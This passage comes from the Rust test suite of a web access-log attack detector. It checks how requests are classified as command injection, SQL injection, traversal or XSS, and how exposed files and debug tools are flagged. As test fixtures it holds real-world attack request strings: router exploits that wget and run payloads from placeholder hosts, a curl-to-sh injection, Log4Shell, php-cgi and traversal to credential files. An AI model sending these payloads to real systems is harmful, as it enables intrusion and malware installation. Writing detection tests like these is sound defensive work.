        ("crs-930120-4", "traversal", r##"203.0.113.50 - - [07/Dec/2026:08:58:06 +0000] "GET /get?foo=arg&path_comp=.ssh/id_rsa HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-942140-1", "sqli", r##"203.0.113.50 - - [07/Dec/2026:09:07:24 +0000] "GET /get?sql_table=pg_catalog HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
    ];
    /// header/cookie/body tests: the access log only shows the bare request - must stay without a hit (no test gaming)
    const CRS_INVISIBLE: &[&str] = &[
        r##"203.0.113.50 - - [07/Dec/2026:08:54:40 +0000] "GET /get HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##,
        r##"203.0.113.50 - - [07/Dec/2026:09:06:34 +0000] "POST /post HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##,
    ];

    fn line(target: &str, status: u16) -> Req {
        parse_line(&format!(r#"203.0.113.5 - - [07/Dec/2026:10:00:00 +0100] "GET {target} HTTP/1.1" {status} 10 "-" "Mozilla/5.0""#)).unwrap()
    }

    /// 0.9.13 regression guard: every CRS test that 0.9.12 recognised gives the same kind; the three visible ones that
    /// were missed are recognised now; header/body tests stay invisible
    #[test]
    fn crs_websatz_still_detected_and_new() {
        for (id, kind, l) in CRS_DETECTED {
            let r = parse_line(l).unwrap_or_else(|| panic!("{id}: not parsed"));
            assert_eq!(attack_pattern_0912(&r), Some(*kind), "{id}: 0.9.12 reference");
            assert_eq!(attack_pattern(&r), Some(*kind), "{id}");
        }
        for (id, kind, l) in CRS_NEW {
            let r = parse_line(l).unwrap();
            assert_eq!(attack_pattern_0912(&r), None, "{id}: missed by 0.9.12");
            assert_eq!(attack_pattern(&r), Some(*kind), "{id}");
        }
        for l in CRS_INVISIBLE {
            assert_eq!(attack_pattern(&parse_line(l).unwrap()), None, "{l}");
        }
    }

    /// real attacks seen in the fleet (addresses replaced by documentation addresses) – recognised by 0.9.12 and 0.9.13
    #[test]
    fn fleet_attacks_stay_detected() {
        for (t, k) in [
            ("/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://203.0.113.7:8088/Mozi.m+-O+/tmp/netgear;sh+netgear&curpath=/&currentsetting.htm=1", "command"),
            ("/shell?cd+/tmp;rm+-rf+*;wget+http://203.0.113.7/jaws;sh+/tmp/jaws", "command"),
            ("/?x=;cd${IFS}/tmp;wget${IFS}http://203.0.113.7/a.sh;sh${IFS}a.sh", "command"),
            ("/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(id>`wget+-O-+http://203.0.113.7/t|sh`)", "command"),
            ("/x$(echo${IFS}a)|/apps/index.php", "command"),
            ("/wp-admin/admin-ajax.php?action=fetch_posts&id[where]=1)+AND+(SELECT+1+FROM+(SELECT(SLEEP(5)))x)--+-", "sqli"),
            ("/ping.cgi?pingIpAddress=google.fr;wget%20http://203.0.113.7/x.sh%20-O%20/tmp/x.sh", "command"),
            // CGI reading the raw query: `&` before a command is still a command
            ("/cgi-bin/diag.cgi?198.51.100.1&wget+http://203.0.113.7/x", "command"),
            ("/cgi-bin/diag.cgi?ip=198.51.100.1&&id", "command"),
            // `&` encoded inside a value
            ("/?host=127.0.0.1%26cat%20x", "command"),
        ] {
            let r = line(t, 404);
            assert_eq!(attack_pattern_0912(&r), Some(k), "0.9.12 reference: {t}");
            assert_eq!(attack_pattern(&r), Some(k), "{t}");
        }
        // only 0.9.13: `${IFS}` alone, `+` as blank (form encoding)
        for (t, k) in [
            ("/cgi-bin/x.cgi?cmd=wget${IFS}http://203.0.113.7/a", "command"),
            ("/?q=1'+or+'1'='1", "sqli"),
            ("/?host=127.0.0.1;+id", "command"),
            ("/?host=127.0.0.1+%26%26+id", "command"),
        ] {
            assert_eq!(attack_pattern(&line(t, 404)), Some(k), "{t}");
        }
    }

    /// live false positives (07.12.2026) and ordinary shop/CMS URLs: parameter separators are no command chaining
    #[test]
    fn parameters_are_no_command_chaining() {
        for t in [
            "/api/automationen/board?pipeline=beratung&ids%5B%5D=4824&ids%5B%5D=3282&ids%5B%5D=4678&ids%5B%5D=4592",
            "/api/automationen/board?pipeline=beratung&id=4824&ls=1&cat=3&sh=2&echo=1",
            "/index.php?option=com_content&view=article&id=5",
            "/index.php?option=com_content&id=5&view=article&catid=2",
            "/shop/?add-to-cart=123&quantity=1",
            "/?wc-ajax=get_refreshed_fragments",
            "/shop/?orderby=price&paged=2",
            "/product-category/toys/?orderby=popularity&id=12&cat=4",
            "/listing?order=name-asc&p=2&id=7",
            "/widgets/cms/navigation/abc?order=topseller&p=2&properties=a|b",
            "/?s=dogs+%26+cat&post_type=product",
            "/?s=rock+%26+roll+%26+cat+stevens",
            "/?a=1&id[]=4&id[]=5",
            "/?x=1&id.x=12&id.y=7",
            "/?s=how+to+protect+id_rsa+keys",
            "/?s=.ssh+folder+permissions",
            "/?q=pg_catalog_docs",
            "/blog/hyde-park.../little-haiti?ref=a",
            "/?s=wait...+what",
        ] {
            assert_eq!(attack_pattern(&line(t, 200)), None, "{t}");
        }
        // what 0.9.12 got wrong here
        assert_eq!(attack_pattern_0912(&line("/index.php?option=com_content&view=article&id=5", 200)), Some("command"));
        assert_eq!(attack_pattern_0912(&line("/api/automationen/board?pipeline=beratung&id=4824&ls=1&cat=3&sh=2&echo=1", 200)), Some("command"));
    }

    /// database tools: system catalogs in their own URLs (2xx/3xx) are no attack; the same request answered 404 (scanner) is
    #[test]
    fn catalog_names_and_db_tools() {
        for t in ["/adminer.php?pgsql=localhost&username=postgres&db=app&ns=pg_catalog", "/phpmyadmin/sql.php?db=mysql&table=user&sql_query=SELECT+*+FROM+mysql.user",
            "/phppgadmin/redirect.php?subject=schema&schema=pg_catalog"] {
            assert_eq!(attack_pattern(&line(t, 200)), None, "{t}");
            assert_eq!(attack_pattern(&line(t, 302)), None, "{t}");
            assert_eq!(attack_pattern(&line(t, 404)), Some("sqli"), "{t}");
        }
        for t in ["/?t=pg_shadow", "/?table=sqlite_master", "/?x=1+from+sys.objects", "/item?id=1;select+*+from+pg_user"] {
            assert_eq!(attack_pattern(&line(t, 200)), Some("sqli"), "{t}");
        }
        // unchanged: information_schema/union select counted on DB tool paths as before (no weakening)
        assert_eq!(attack_pattern(&line("/adminer.php?db=information_schema", 200)), Some("sqli"));
        // only in the query, never in the path (path probing stays statistics with a threshold)
        assert_eq!(attack_pattern(&line("/pg_catalog/", 404)), None);
        assert_eq!(attack_pattern(&line("/.ssh/id_rsa", 404)), None);
        assert_eq!(attack_pattern(&line("/static/win.ini", 404)), None);
    }

    #[test]
    fn home_files_and_dots_in_query_values() {
        for t in ["/?f=.ssh/id_ed25519", "/?f=/root/.ssh/authorized_keys", "/?f=~/.bash_history", "/?file=../.aws/credentials", "/?p=....//....//etc",
            "/?f=.../.../x", "/?f=c:/windows/system.ini"] {
            assert_eq!(attack_pattern(&line(t, 404)), Some("traversal"), "{t}");
        }
        for t in ["/?f=my.ssh.notes", "/?s=bash_history", "/?f=credentials.txt", "/?q=.../x"] {
            assert_eq!(attack_pattern(&line(t, 404)), None, "{t}");
        }
    }

    /// cost per call, 0.9.12 vs 0.9.13 (run: cargo test --release -p tyrosd-source-weblog -- --ignored --nocapture timing)
    #[test]
    #[ignore]
    fn timing_attack_pattern() {
        let mut reqs: Vec<Req> = CRS_DETECTED.iter().chain(CRS_NEW.iter()).map(|(_, _, l)| parse_line(l).unwrap()).collect();
        for t in ["/", "/wp-content/themes/x/style.css?ver=6.4.2", "/index.php?option=com_content&view=article&id=5&Itemid=101",
            "/shop/?orderby=price&paged=2&filter_color=red&query_type_color=or", "/?s=how+to+protect+my+server&post_type=post",
            "/api/automationen/board?pipeline=beratung&ids%5B%5D=4824&ids%5B%5D=3282&ids%5B%5D=4678&ids%5B%5D=4592", "/assets/app.js"] {
            reqs.push(line(t, 200));
        }
        let n = 20_000;
        for (name, f) in [("0.9.12", attack_pattern_0912 as fn(&Req) -> Option<&'static str>), ("0.9.13", attack_pattern)] {
            let mut hits = 0;
            let t0 = Instant::now();
            for _ in 0..n {
                for r in &reqs {
                    hits += f(r).is_some() as usize;
                }
            }
            let per = t0.elapsed().as_nanos() as f64 / (n * reqs.len()) as f64;
            println!("{name}: {per:.0} ns per request ({} requests, {hits} hits)", n * reqs.len());
        }
    }

    /// review 07.12.2026: forms 0.9.12 recognised that the per-parameter check alone lost – payload behind 64 dummy
    /// parameters, a payload split by the first `?`, a dotted program after a raw `&`
    #[test]
    fn review_0913_no_lost_hits() {
        let pad = "a&".repeat(64);
        let target = format!("/cgi-bin/x.cgi?{pad}x=;wget+http://203.0.113.7/a");
        let php = r#"203.0.113.50 - - [07/Dec/2026:10:00:00 +0000] "GET /<?php echo 1;?> HTTP/1.1" 404 10 "-" "x""#;
        for (r, k) in [
            (line(&target, 404), "command"),
            (parse_line(php).unwrap(), "code"),
            (line("/cgi-bin/diag.cgi?198.51.100.1&python3.8%20-c%20x", 404), "command"),
            (line("/cgi-bin/diag.cgi?198.51.100.1&nc.traditional%20-e%20x", 404), "command"),
            (line("/?q=<svg&onload=confirm(1)>", 404), "xss"),
        ] {
            assert_eq!(attack_pattern_0912(&r), Some(k), "0.9.12 reference: {}?{}", r.path, r.query);
            assert_eq!(attack_pattern(&r), Some(k), "{}?{}", r.path, r.query);
        }
        for t in ["/?a=1&id.x=12&id.y=7", "/?x=1&cat.id=5", "/?x=1&id-token=5&sh.v=2"] {
            assert_eq!(attack_pattern(&line(t, 200)), None, "{t}");
        }
    }

    #[test]
    fn form_decoding() {
        assert_eq!(form_decode("a+b%2Bc"), "a b+c");
        assert_eq!(url_decode("a+b"), "a+b");
        let (plain, form) = query_parts("a=1+2&&b=%26&c");
        assert_eq!(plain, vec!["a=1+2", "b=&", "c"]);
        assert_eq!(form, vec!["a=1 2"]);
    }

    #[test]
    fn attack_attempt_sends_statistics_early_with_marker() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.probes_since = Instant::now() - Duration::from_secs(20);
        let r = parse_line(r#"203.0.113.5 - - [05/Dec/2026:10:00:00 +0100] "GET /?id=1%20UNION%20SELECT%201 HTTP/1.1" 200 10 "-" "x""#).unwrap();
        assert!(a.feed(&r, "l").is_empty());
        let Some(Out::Detect(d)) = a.flush(false).into_iter().next() else { panic!("no early statistics") };
        assert_eq!(d.rule, "web_probes");
        assert!(d.detail.contains("[attack:sqli] /?id="), "{}", d.detail);
        // next one only after PROBES_EARLY
        assert!(a.feed(&r, "l").is_empty());
        assert!(a.flush(false).is_empty());
        // 50 ordinary probes of one IP → urgent as well
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        b.probes_since = Instant::now() - Duration::from_secs(20);
        let p = parse_line(r#"198.51.100.4 - - [05/Dec/2026:10:00:00 +0100] "GET /phpmyadmin/ HTTP/1.1" 404 10 "-" "x""#).unwrap();
        for _ in 0..49 {
            b.feed(&p, "l");
        }
        assert!(b.flush(false).is_empty());
        b.feed(&p, "l");
        assert_eq!(b.flush(false).len(), 1);
    }

    /// B8 (0.9.15): unambiguous attack attempts are marked and sent at once; generic matches and the known false hit stay
    /// unmarked
    #[test]
    fn unambiguous_attacks_are_marked() {
        let req = |target: &str, ua: &str| {
            parse_line(&format!(r#"203.0.113.5 - - [08/Dec/2026:10:00:00 +0100] "GET {target} HTTP/1.1" 200 10 "-" "{ua}""#)).unwrap()
        };
        let sure = |target: &str, ua: &str| {
            let r = req(target, ua);
            attack_pattern(&r).is_some_and(|k| unambiguous_attack(&r, k))
        };
        for t in [
            "/?id=1%20UNION%20SELECT%201,2,3--",
            "/index.php?id=1+union+all+select+null,version()",
            "/x.php?id=1%20AND%20extractvalue(1,concat(0x7e,version()))",
            "/shop?cat=1'%20AND%20SLEEP(5)--%20-",
            "/cgi-bin/luci?x=;cd%20/tmp;wget%20http://198.51.100.9/x.sh;chmod%20777%20x.sh;sh%20x.sh",
            "/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://198.51.100.9:8080/Mozi.m+-O+/tmp/netgear;sh+netgear",
            "/?q=$(curl%20-s%20http://198.51.100.9/a|sh)",
            "/?x=a;cat${IFS}/etc/hostname",
            "/?file=../../../../etc/passwd",
            "/index.php?page=/proc/self/environ",
            "/php-cgi/php-cgi.exe?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input",
        ] {
            assert!(sure(t, "Mozilla/5.0"), "{t}");
        }
        assert!(sure("/", "${jndi:ldap://198.51.100.9/a}"), "Log4Shell in the user agent");
        for (t, ua) in [
            ("/?q=%3Cscript%3Ealert(1)%3C/script%3E", "Mozilla/5.0"),
            ("/?id=1%20AND%201=1--%20", "Mozilla/5.0"),
            ("/?cmd=;id", "Mozilla/5.0"),
            ("/?x=../../config.php", "Mozilla/5.0"),
            ("/", "sqlmap/1.7"),
            ("/api/automationen/board?status=1&ids[]=4824&ids[]=4825&view=list", "Mozilla/5.0"),
            ("/api/automationen/board?ids%5B%5D=4824&id=5", "Mozilla/5.0"),
            ("/blog?s=how+to+use+wget+and+curl", "Mozilla/5.0"),
        ] {
            assert!(!sure(t, ua), "{t} {ua}");
        }
        // marked in the statistics with status and size (B7), sent without waiting for PROBES_EARLY
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.probes_since = Instant::now() - Duration::from_secs(3);
        let mut r = req("/?file=../../../../etc/passwd", "x");
        r.size = 2048;
        assert!(a.feed(&r, "l").is_empty());
        let Some(Out::Detect(d)) = a.flush(false).into_iter().next() else { panic!("not sent at once") };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        let ip = &v["ips"][0];
        assert_eq!(ip["sure"].as_u64(), Some(1));
        let p = &ip["paths"][0];
        assert!(p[0].as_str().unwrap().starts_with("[attack:traversal] "));
        assert_eq!(p[1].as_u64(), Some(1));
        assert_eq!(p[2], serde_json::json!({ "st": { "200": 1 }, "b": [2048, 2048], "sure": true }));
        // a generic attack match waits for PROBES_EARLY and carries no marker
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        b.probes_since = Instant::now() - Duration::from_secs(3);
        b.feed(&req("/?cmd=;id", "x"), "l");
        assert!(b.flush(false).is_empty());
        let Some(Out::Detect(d)) = b.flush(true).into_iter().next() else { panic!() };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        assert!(v["ips"][0].get("sure").is_none() && v["ips"][0]["paths"][0][2].get("sure").is_none());
        assert_eq!(v["ips"][0]["paths"][0][2]["st"], serde_json::json!({ "200": 1 }));
    }

    #[test]
    fn installer_path_table() {
        for (p, want) in [
            ("/core/install.php", true),
            ("/sub/core/install.php?rewrite=ok", true),
            ("/install.php", true),
            ("/CORE/Install.php", true),
            ("/wp-admin/install.php", false),
            ("/administrator/install.php", false),
            ("/installation/install.php", false),
            ("/phpmyadmin/install.php", false),
            ("/core/install.phpx", false),
            ("/index.php", false),
        ] {
            assert_eq!(installer_path(p), want, "{p}");
        }
    }

    #[test]
    fn installer_call_is_reported_among_many_scanner_paths() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        let line = |m: &str, p: &str, st: u16| format!(r#"198.51.100.9 - - [23/Nov/2026:07:17:00 +0100] "{m} {p} HTTP/1.1" {st} 400 "-" "x""#);
        for i in 0..25 {
            let r = parse_line(&line("GET", &format!("/phpmyadmin{i}/index.php"), 404)).unwrap();
            a.feed(&r, "l");
        }
        let r = parse_line(&line("GET", "/core/install.php?rewrite=ok", 200)).unwrap();
        assert!(a.feed(&r, "l").is_empty());
        assert!(a.probes_urgent, "reported soon");
        assert!(!a.probes_sure, "no web-scanner measure");
        let Some(Out::Detect(d)) = a.flush(true).into_iter().next() else { panic!("no statistics") };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        let paths = v["ips"][0]["paths"].as_array().unwrap();
        assert_eq!(paths.len(), 8);
        assert_eq!(paths[0][0].as_str(), Some("/core/install.php"));
        assert_eq!(paths[0][2]["st"], serde_json::json!({ "200": 1 }));
        assert_eq!(paths[0][2]["inst"], serde_json::json!(true));
        assert!(paths[0][2].get("sure").is_none());
        // an installer answered with 403 (finished site) is not reported through this way
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        b.feed(&parse_line(&line("GET", "/core/install.php", 403)).unwrap(), "l");
        assert!(b.flush(true).is_empty());
    }

    #[test]
    fn redirected_scanner_paths_count_as_probes() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        for (p, st) in [("/.env", 301), ("/phpmyadmin/index.php", 302), ("/wp-config.php.save", 302), ("/about-us", 301)] {
            let r = parse_line(&format!(r#"198.51.100.9 - - [23/Nov/2026:07:17:00 +0100] "GET {p} HTTP/1.1" {st} 400 "-" "x""#)).unwrap();
            assert!(a.feed(&r, "l").is_empty(), "{p}");
        }
        let Some(Out::Detect(d)) = a.flush(true).into_iter().next() else { panic!("no statistics") };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        assert_eq!(v["ips"][0]["n"].as_u64(), Some(3), "three scanner paths, the normal page does not count");
    }

    /// RC3 (vhost): a server block written in ONE line is read like the multi-line form (lab case M36: no vhost was found)
    #[test]
    fn one_line_server_blocks_are_read() {
        let c = "server { listen 80; server_name a.lab; root /x; }
server { listen 80; server_name b.lab www.b.lab; root /var/www/b; access_log /var/log/nginx/b.log; } # two sites
# server { server_name c.lab; root /no; }
";
        assert_eq!(parse_roots(c), vec!["/x", "/var/www/b"]);
        assert_eq!(parse_sites(c), vec![("/x".to_string(), "a.lab".to_string()), ("/var/www/b".to_string(), "b.lab, www.b.lab".to_string())]);
        let v = servers::parse_log_vhosts("nginx", c, "/etc/nginx");
        assert_eq!(v, vec![("/var/log/nginx/b.log".to_string(), "b.lab".to_string())]);
        // mixed with the multi-line form, a location block inside
        let m = "server { listen 80; server_name m.lab; location / { root /y; } }
server {
  server_name n.lab;
  root /z;
}
";
        assert_eq!(parse_sites(m), vec![("/y".to_string(), "m.lab".to_string()), ("/z".to_string(), "n.lab".to_string())]);
    }

    #[test]
    fn roots_from_config() {
        let c = "server {\n  server_name shop.example www.shop.example _;\n  root /var/www/shop/public;\n  location / { root $doc; }\n}\n\
                 <VirtualHost *:80>\n  ServerName blog.example:80\n  DocumentRoot \"/srv/blog/\"\n</VirtualHost>\nserver {\n  root /var/www/html;\n}";
        assert_eq!(parse_roots(c), vec!["/var/www/shop/public", "/srv/blog", "/var/www/html"]);
        assert_eq!(
            parse_sites(c),
            vec![
                ("/var/www/shop/public".to_string(), "shop.example, www.shop.example".to_string()),
                ("/srv/blog".to_string(), "blog.example".to_string()),
                ("/var/www/html".to_string(), String::new()),
            ]
        );
    }

    #[test]
    fn sensitive_files() {
        for p in ["/.env", "/.git/config", "/backup.sql.gz", "/wp-config.php.bak", "/wp-config.php~", "/app/etc/env.php.old", "/phpinfo.php", "/server-status"] {
            assert!(sensitive(p).is_some(), "{p}");
        }
        for p in ["/index.php", "/wp-config.php", "/environment.html", "/blog/.envelope", "/test.php"] {
            assert!(sensitive(p).is_none(), "{p}");
        }
    }

    #[test]
    fn env_and_config_copies_are_sensitive() {
        for p in ["/env.txt", "/env-sicherung.txt", "/env_backup", "/.env.local", "/env.production", "/sites/default/settings.php.bak", "/typo3conf/LocalConfiguration.php.bak",
            "/config/LocalConfiguration.php~", "/sites/default/settings.local.php.old"] {
            assert!(sensitive(p).is_some(), "{p}");
        }
        for p in ["/env.js", "/env-config.js", "/env.json", "/env.php", "/environment.txt", "/envelope.txt", "/env", "/assets/env.css", "/sites/default/settings.php"] {
            assert!(sensitive(p).is_none(), "{p}");
        }
    }
    fn sev_of(o: &[Out]) -> Vec<(String, String)> {
        o.iter().filter_map(|x| if let Out::Detect(d) = x { Some((d.rule.clone(), d.severity.clone())) } else { None }).collect()
    }

    #[test]
    fn spa_catch_all_is_a_hint_not_an_alarm() {
        // live case 18.12.2026: single page application answers every address with the same page
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        assert!(a.feed(&bf_line("GET", "/", 200, 1449, "203.0.113.5"), "l").is_empty());
        let o = a.feed(&bf_line("GET", "/_profiler/phpinfo", 200, 1449, "198.51.100.7"), "l");
        assert_eq!(sev_of(&o), vec![("web_sensitive_file_served".to_string(), "info".to_string())], "home page of the same size counts: hint only");
        assert!(matches!(&o[..], [Out::Detect(d)] if d.detail.contains("Hardening")));
        for p in ["/.env", "/phpinfo.php", "/_debugbar/open", "/info.php"] {
            let o = a.feed(&bf_line("GET", p, 200, 1449 + 7, "198.51.100.7"), "l");
            assert!(sev_of(&o).iter().all(|(_, s)| s == "info"), "{p}: {:?}", sev_of(&o));
        }
    }

    #[test]
    fn catch_all_hint_is_sent_once_per_day_and_website() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.feed(&bf_line("GET", "/", 200, 1449, "203.0.113.5"), "l");
        let n = |a: &mut Analyzer, p: &str| a.feed(&bf_line("GET", p, 200, 1449, "198.51.100.7"), "l").len();
        assert_eq!(n(&mut a, "/.env"), 1, "first hint");
        // an hour later the generic once() would allow it again; the daily limit must not
        a.seen.clear();
        assert_eq!(n(&mut a, "/.git/config"), 0, "no second hint within the day");
        // a real file of another size on the same site still alarms
        let real = a.feed(&bf_line("GET", "/backup.sql", 200, 90_000, "198.51.100.7"), "l");
        assert!(sev_of(&real).iter().any(|(_, s)| s != "info"), "{:?}", sev_of(&real));
        // after a day the hint may come again
        a.catchall_sent.values_mut().for_each(|t| *t = Instant::now() - Duration::from_secs(25 * 3600));
        a.seen.clear();
        assert_eq!(n(&mut a, "/phpinfo.php"), 1);
    }

    /// Test (C-Tester): the daily limit is per website, never hides a real finding (also right after a hint of the same website),
    /// does not use up the report budget while it blocks, and fails open at the memory limit
    #[test]
    fn catch_all_daily_limit_is_per_website_and_never_hides_real_findings() {
        let root = std::env::temp_dir().join(format!("ca-{}", std::process::id()));
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join(".env"), vec![b'x'; 812]).unwrap();
        let line = |site: &str, p: &str, sz: u64| parse_line(&format!(r#"{site}:443 198.51.100.7 - - [10/Dec/2026:12:00:00 +0100] "GET {p} HTTP/1.1" 200 {sz} "-" "x""#)).unwrap();
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.feed(&line("a.example", "/", 1449), "l");
        a.feed(&line("b.example", "/", 1449), "l");
        assert_eq!(a.feed(&line("a.example", "/.git/config", 1449), "l").len(), 1, "hint site a");
        assert_eq!(a.feed(&line("b.example", "/.git/config", 1449), "l").len(), 1, "site b has its own hint");
        // the budget is not used by blocked hints: many more probes of the same site do not use it up
        let used = a.budget.1;
        for p in ["/.env", "/phpinfo.php", "/info.php", "/.aws/credentials", "/dump.sql", "/database.sql", "/backup.sql.gz", "/.git/HEAD"] {
            a.seen.clear();
            assert_eq!(a.feed(&line("a.example", p, 1449), "l").len(), 0, "{p}: no second hint within the day");
        }
        assert_eq!(a.budget.1, used, "a blocked hint must not use up the report budget");
        // directly after the hint of a.example: a debug tool of another size and a real file on disk still alarm (high)
        a.seen.clear();
        let tool = a.feed(&line("a.example", "/_ignition/health-check", 120), "l");
        assert_eq!(sev_of(&tool)[0].1, "high", "{:?}", sev_of(&tool));
        a.roots = vec![root.to_string_lossy().into_owned()];
        let real = a.feed(&line("a.example", "/.env", 812), "l");
        assert!(sev_of(&real).iter().any(|(r, s)| r == "web_sensitive_file_served" && s == "high"), "{:?}", sev_of(&real));
        std::fs::remove_dir_all(&root).ok();
        // memory limit: full map of fresh entries -> a new website still gets its hint (fail open), the map does not grow
        let mut m = Analyzer::new(Arc::new(RecentPhp::default()));
        for i in 0..1000 {
            m.catchall_sent.insert(format!("s{i}"), Instant::now());
        }
        m.feed(&line("n.example", "/", 1449), "l");
        assert_eq!(m.feed(&line("n.example", "/.env", 1449), "l").len(), 1, "fail open at the limit");
        assert!(m.catchall_sent.len() <= 1000, "{}", m.catchall_sent.len());
        // expired entries are cleaned when the limit is reached
        m.catchall_sent.values_mut().for_each(|t| *t = Instant::now() - Duration::from_secs(25 * 3600));
        m.seen.clear();
        assert_eq!(m.feed(&line("n.example", "/.git/config", 1449), "l").len(), 1);
        assert!(m.catchall_sent.len() < 1000 && m.catchall_sent.contains_key("n.example"), "{}", m.catchall_sent.len());
    }

    #[test]
    fn catch_all_without_home_needs_three_different_addresses() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        let o1 = a.feed(&bf_line("GET", "/_profiler/latest", 200, 8087, "198.51.100.7"), "l");
        assert_eq!(sev_of(&o1)[0].1, "high", "first address alone is still reported");
        let o2 = a.feed(&bf_line("GET", "/.env", 200, 8100, "198.51.100.7"), "l");
        assert_eq!(sev_of(&o2)[0].1, "medium");
        let o3 = a.feed(&bf_line("GET", "/_wdt/abc", 200, 8087, "198.51.100.7"), "l");
        assert_eq!(sev_of(&o3), vec![("web_sensitive_file_served".to_string(), "info".to_string())]);
        // the same address three times is no evidence
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        for ip in ["198.51.100.1", "198.51.100.2", "198.51.100.3"] {
            b.feed(&bf_line("GET", "/_profiler/latest", 200, 8087, ip), "l");
        }
        assert!(!b.catchall_observe(&bf_line("GET", "/_profiler/latest", 200, 8087, "198.51.100.4"), "l"));
    }

    #[test]
    fn real_findings_of_another_size_stay_alarms_on_a_catch_all_site() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.feed(&bf_line("GET", "/", 200, 1449, "203.0.113.5"), "l");
        a.feed(&bf_line("GET", "/zz/.git/config", 200, 1449, "198.51.100.7"), "l"); // confirmed catch-all
        let env = a.feed(&bf_line("GET", "/.env", 200, 800, "198.51.100.7"), "l");
        assert_eq!(sev_of(&env)[0].1, "medium", "{:?}", sev_of(&env)); // web root unknown: not checked on disk
        let ph = a.feed(&bf_line("GET", "/phpinfo.php", 200, 80_000, "198.51.100.7"), "l");
        assert_eq!(sev_of(&ph)[0].0, "web_sensitive_file_served");
        assert_ne!(sev_of(&ph)[0].1, "info");
        let tool = a.feed(&bf_line("GET", "/_ignition/health-check", 200, 120, "198.51.100.7"), "l");
        assert_eq!(sev_of(&tool)[0].1, "high");
        // other website: no evidence carried over
        let other = a.feed(&parse_line(r#"other.example:443 198.51.100.7 - - [10/Dec/2026:12:00:00 +0100] "GET /_profiler/x HTTP/1.1" 200 1449 "-" "x""#).unwrap(), "l2");
        assert_eq!(sev_of(&other)[0].1, "high");
    }

    #[test]
    fn catch_all_memory_is_bounded() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        for i in 0..2000 {
            a.catchall_observe(&bf_line("GET", "/.env", 200, 100 + i * 200, "198.51.100.7"), &format!("site{}", i % 800));
        }
        assert!(a.catchall.len() <= 500 && a.catchall.values().all(|v| v.len() <= 6 && v.iter().all(|c| c.paths.len() <= 8)));
        let r = bf_line("GET", "/.env", 200, 900_000, "198.51.100.7");
        assert!(!a.catchall_observe(&r, "big"), "large answers are never a catch-all");
    }

    #[test]
    fn exposed_tools_are_reported_when_they_answer() {
        for p in ["/_ignition/health-check", "/_ignition/execute-solution", "/_debugbar/open", "/_profiler/latest", "/app_dev.php/login", "/telescope/requests", "/horizon", "/typo3/install.php", "/index.php/_ignition/health-check"] {
            assert!(exposed_tool(p).is_some(), "{p}");
        }
        // 0.9.19: real dashboards, also under a short prefix; content pages named like the tool are no dashboard
        for p in ["/horizon/dashboard", "/horizon/api/stats", "/telescope/telescope-api/requests", "/admin/horizon", "/admin/horizon/", "/ops/telescope/queries",
            "/Horizon", "/app/horizon/dashboard"] {
            assert!(exposed_tool(p).is_some(), "{p}");
        }
        for p in ["/en/trips/coast/sights/horizon/", "/de/horizon/", "/en-gb/telescope", "/travel/spain/costa-dorada/horizon",
            "/trips/horizon/report.html", "/shop/telescope/accessories-2026"] {
            assert!(exposed_tool(p).is_none(), "{p}");
        }
        for p in ["/", "/blog/ignition-switch", "/horizons-of-tech", "/telescopes.html", "/typo3/index.php", "/wp-login.php", "/profiler-tips", "/app_development.php"] {
            assert!(exposed_tool(p).is_none(), "{p}");
        }
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        let ok = a.feed(&bf_line("GET", "/_ignition/health-check", 200, 120, "198.51.100.7"), "l");
        assert!(matches!(ok.as_slice(), [Out::Detect(d)] if d.rule == "web_sensitive_file_served" && d.severity == "high" && d.detail.contains("Ignition")), "{}", ok.len());
        assert!(a.feed(&bf_line("GET", "/_ignition/health-check", 200, 120, "198.51.100.8"), "l").is_empty(), "once an hour per site and tool");
        assert!(a.feed(&bf_line("GET", "/_debugbar/open", 404, 120, "198.51.100.7"), "l").is_empty(), "refused/not there: nothing");
        assert!(a.feed(&bf_line("GET", "/telescope", 403, 120, "198.51.100.7"), "l").is_empty());
    }


    #[test]
    fn nikto_404_probe_is_a_tool_even_with_forged_agent() {
        let r = bf_line("PUT", "/nikto-test-jMRvB2MA.html", 404, 48233, "198.51.100.7");
        assert_eq!(attack_pattern(&r), Some("tool"));
        assert_eq!(attack_pattern_0912(&r), Some("tool"));
        assert_eq!(attack_pattern(&bf_line("GET", "/blog/nikon-test.html", 404, 100, "198.51.100.7")), None);
    }

    #[test]
    fn attack_mark_is_not_buried_by_scanner_paths() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        for i in 0..40 {
            a.feed(&bf_line("GET", &format!("/backup{i}.sql"), 404, 100, "198.51.100.9"), "l");
        }
        a.feed(&bf_line("PUT", "/nikto-test-AbCd1234.html", 404, 100, "198.51.100.9"), "l");
        let Some(Out::Detect(d)) = a.flush(true).into_iter().next() else { panic!("no statistics") };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
